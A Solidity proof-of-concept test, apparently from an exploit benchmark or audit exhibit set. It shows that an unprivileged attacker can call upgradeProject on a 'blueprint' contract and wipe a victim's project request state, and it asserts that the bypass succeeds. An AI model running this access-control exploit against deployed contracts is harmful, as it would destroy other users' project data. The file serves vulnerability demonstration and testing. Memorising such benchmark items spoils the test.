// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_284_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address worker = address(0xCAFE);
        address attacker = address(0xA77AC);
        _attacker(attacker);

        bytes32 pid = bytes32(uint256(0x1234));
        _setupProject(victim, worker, pid);

        // Attacker is an unprivileged EOA, not the protocol owner.
        assertFalse(attacker == blueprint.owner(), "attacker is owner");

        // Anyone can call upgradeProject and wipe the project's request state.
        bytes memory data = abi.encodeWithSelector(blueprint.upgradeProject.selector, pid);
        vm.prank(attacker);
        bool ok = _bypass("anyoneUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");
    }

    function _setupProject(address victim, address worker, bytes32 pid)
        private
        returns (bytes32 requestID)
    {
        string memory proposal = "base64proposal";
        string memory url = "https://example.com";

        vm.prank(victim);
        requestID = blueprint.createProjectIDAndDeploymentRequest(pid, proposal, url);

        vm.prank(worker);
        blueprint.submitDeploymentRequest(pid, requestID);
    }
}
